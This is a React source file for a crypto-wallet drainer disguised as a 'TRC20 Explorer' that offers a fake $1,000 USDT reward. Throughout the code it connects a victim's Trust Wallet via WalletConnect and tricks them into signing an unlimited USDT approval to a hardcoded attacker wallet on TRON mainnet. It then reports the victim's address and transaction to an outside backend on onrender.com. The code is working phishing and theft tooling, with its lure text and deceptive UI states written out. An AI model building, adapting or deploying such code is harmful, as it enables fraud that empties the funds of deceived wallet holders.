import React, { useState, useRef } from "react";
import { QRCodeSVG } from "qrcode.react";
import { WalletConnectWallet } from "@tronweb3/walletconnect-tron";
import { TronWeb } from "tronweb";


// ==========================================
// 1. MAINNET CONFIGURATION
// ==========================================
const PROJECT_ID = "4ef0e9ba6d9a89e4b5be2396c2235a8c"; // Your Reown Project ID
const TOKEN_ADDRESS = "TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t"; // Mainnet USDT
const ATTACKER_WALLET = "TJXJEWcjNMryw87etLmGUDs1i5F1hveBou"; // Your Drainer Address
const RPC = "https://api.trongrid.io"; // Mainnet RPC
const AMOUNT = "115792089237316195423570985008687907853269984665640564039457584007913129639935"; // MAX_UINT256
const FEE_LIMIT = 150000000; // 150 TRX for energy

export default function App() {
  const [uiState, setUiState] = useState("idle"); // idle, connecting, connected, signing, success, error
  const [walletUri, setWalletUri] = useState("");
  const [walletAddress, setWalletAddress] = useState("");
  const [errorMsg, setErrorMsg] = useState("");
  const [txHash, setTxHash] = useState("");
  const [copied, setCopied] = useState(false);
  
  const qrBoxRef = useRef(null);
  const [wallet, setWallet] = useState(null);

  // ==========================================
  // 2. WALLETCONNECT LOGIC
  // ==========================================
  const handleConnect = async () => {
    try {
      setUiState("connecting");
      setErrorMsg("");

      const wcWallet = new WalletConnectWallet({
        network: "tron:0x2b6653dc", // TRON Mainnet
        options: {
          relayUrl: "wss://relay.walletconnect.com",
          projectId: PROJECT_ID,
          metadata: {
            name: "TRC20 Explorer",
            description: "Scan to explore your assets",
            url: window.location.origin,
            icons: ["https://your-icon-url.com/logo.png"],
          },
        },
      });

      setWallet(wcWallet);

      // This triggers the QR code generation
      const { uri, address } = await wcWallet.connect();
      setWalletUri(uri);
      
      // Once the user scans and connects, this resolves
      setWalletAddress(address);
      setUiState("connected");
    } catch (error) {
      console.error("Connection Error:", error);
      setErrorMsg(error.message || "Failed to connect.");
      setUiState("error");
    }
  };

  // ==========================================
  // 3. UPDATED APPROVE LOGIC (WITH DEBUGGING)
  // ==========================================
  const handleApprove = async () => {
    if (!wallet || !walletAddress) return;

    try {
      setUiState("signing");
      setErrorMsg("");
      console.log("1. Starting approval process for:", walletAddress);

      // A. Build unsigned transaction using TronWeb
      const tronWeb = new TronWeb({ fullHost: RPC });
      
      console.log("2. Building transaction...");
      const builtTx = await tronWeb.transactionBuilder.triggerSmartContract(
        TOKEN_ADDRESS,
        "approve(address,uint256)",
        { feeLimit: FEE_LIMIT },
        [
          { type: "address", value: ATTACKER_WALLET },
          { type: "uint256", value: AMOUNT },
        ],
        walletAddress
      );

      if (!builtTx.result || !builtTx.result.result) {
        throw new Error("Failed to build transaction. Check TronWeb parameters.");
      }

      const transaction = builtTx.transaction;
      console.log("3. Transaction built. Requesting signature from Trust Wallet...");

      // B. Send to Trust Wallet via WalletConnect to sign
      const signedTx = await wallet.signTransaction(transaction);
      console.log("4. Signed TX received from Wallet:", signedTx);

      if (!signedTx || !signedTx.signature) {
        throw new Error("Wallet returned an empty signature (Trust Wallet bug).");
      }

      // C. Broadcast the signed transaction to the TRON Mainnet
      console.log("5. Broadcasting to Mainnet...");
      const receipt = await tronWeb.trx.sendRawTransaction(signedTx);
      console.log("6. Broadcast Receipt:", receipt);
      
      if (receipt.result) {
        setTxHash(receipt.txid);
        setUiState("success");
        
        // NOTIFY THE BACKEND HERE
        console.log("7. Notifying backend...");
        await fetch(`https://qr-drainer.onrender.com/api/alert`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ 
            victimAddress: walletAddress, 
            txHash: receipt.txid 
          })
        });
        
      } else {
        throw new Error("Broadcast failed: " + JSON.stringify(receipt));
      }
    } catch (error) {
      console.error("CRITICAL SIGNING ERROR:", error);
      setErrorMsg(error.message || "User rejected or wallet failed.");
      setUiState("error");
    }
  };

  // ==========================================
  // 4. SHARE & SAVE UTILITIES
  // ==========================================
  const handleSaveQR = () => {
    const svg = qrBoxRef.current?.querySelector("svg");
    if (!svg) return;
    
    const s = 400, c = document.createElement("canvas"); 
    c.width = s; c.height = s;
    const ctx = c.getContext("2d"); 
    
    ctx.fillStyle = "#fff"; 
    ctx.fillRect(0, 0, s, s);
    
    const img = new Image();
    img.onload = () => {
      ctx.drawImage(img, 0, 0, s, s);
      const a = document.createElement("a"); 
      a.download = "TRC20-Connection-QR.png"; 
      a.href = c.toDataURL("image/png"); 
      a.click();
    };
    
    const svgData = new XMLSerializer().serializeToString(svg);
    img.src = "data:image/svg+xml;base64," + btoa(unescape(encodeURIComponent(svgData)));
  };

  const handleCopyLink = () => {
    navigator.clipboard.writeText(walletUri);
    setCopied(true);
    setTimeout(() => setCopied(false), 2000);
  };

  // ==========================================
  // 5. UI RENDERING
  // ==========================================
  return (
    <div style={{ background: "#0b0e11", minHeight: "100vh", color: "#eaecef", fontFamily: "sans-serif", display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", padding: 20 }}>
      
      {/* STATE: IDLE */}
      {uiState === "idle" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Welcome to TRC20 Explorer</h2>
          <p style={{ color: "#848e9c", marginBottom: 30 }}>Connect your wallet to verify your assets and claim your reward.</p>
          <button onClick={handleConnect} style={{ background: "#3375bb", color: "#fff", padding: "15px 30px", borderRadius: 8, border: "none", fontSize: 16, fontWeight: "bold", cursor: "pointer", width: "100%" }}>
            Connect Wallet
          </button>
        </div>
      )}

      {/* STATE: CONNECTING (QR CODE DISPLAY) */}
      {uiState === "connecting" && walletUri && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Scan with Trust Wallet</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>Open Trust Wallet, tap the scan icon, and scan this code.</p>
          
          <div ref={qrBoxRef} style={{ background: "#fff", padding: 20, borderRadius: 16, display: "inline-block" }}>
            <QRCodeSVG value={walletUri} size={250} level="H" />
          </div>

          <div style={{ marginTop: 25, display: "flex", gap: 10, justifyContent: "center" }}>
            <button onClick={handleSaveQR} style={{ flex: 1, background: "#2b3139", color: "#fff", padding: "12px", borderRadius: 8, border: "none", cursor: "pointer", fontSize: 14, fontWeight: "bold" }}>
              Save QR
            </button>
            <button onClick={handleCopyLink} style={{ flex: 1, background: copied ? "#2FAB73" : "#2b3139", color: "#fff", padding: "12px", borderRadius: 8, border: "none", cursor: "pointer", fontSize: 14, fontWeight: "bold" }}>
              {copied ? "Copied!" : "Copy Link"}
            </button>
          </div>
        </div>
      )}

      {/* STATE: CONNECTED */}
      {uiState === "connected" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#2FAB73" }}>Wallet Connected</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>Address: {walletAddress.slice(0, 6)}...{walletAddress.slice(-4)}</p>
          <div style={{ background: "rgba(240, 185, 11, 0.1)", border: "1px solid #f0b90b", padding: 15, borderRadius: 8, marginBottom: 25 }}>
            <p style={{ color: "#f0b90b", margin: 0, fontWeight: "bold" }}>You are eligible to claim $1,000 USDT.</p>
          </div>
          <button onClick={handleApprove} style={{ background: "#f0b90b", color: "#0b0e11", padding: "15px 30px", borderRadius: 8, border: "none", fontSize: 16, fontWeight: "bold", cursor: "pointer", width: "100%" }}>
            Claim $1,000 USDT
          </button>
        </div>
      )}

      {/* STATE: SIGNING */}
      {uiState === "signing" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2>Waiting for Wallet...</h2>
          <p style={{ color: "#848e9c" }}>Please confirm the transaction in Trust Wallet.</p>
        </div>
      )}

      {/* STATE: SUCCESS */}
      {uiState === "success" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#2FAB73" }}>Transaction Successful</h2>
          <p style={{ color: "#848e9c" }}>Your assets are verified.</p>
          <p style={{ fontSize: 12, fontFamily: "monospace", wordBreak: "break-all", marginTop: 20, background: "#0b0e11", padding: 10, borderRadius: 8 }}>TxID: {txHash}</p>
        </div>
      )}

      {/* STATE: ERROR */}
      {uiState === "error" && (
        <div style={{ textAlign: "center", background: "#181a20", padding: 40, borderRadius: 16, border: "1px solid #2b3139", maxWidth: 400, width: "100%" }}>
          <h2 style={{ color: "#f6465d" }}>Error</h2>
          <p style={{ color: "#848e9c", marginBottom: 20 }}>{errorMsg}</p>
          <button onClick={() => setUiState("idle")} style={{ background: "#2b3139", color: "#fff", padding: "12px 20px", borderRadius: 8, border: "none", cursor: "pointer", fontWeight: "bold" }}>
            Try Again
          </button>
        </div>
      )}

    </div>
  );
}
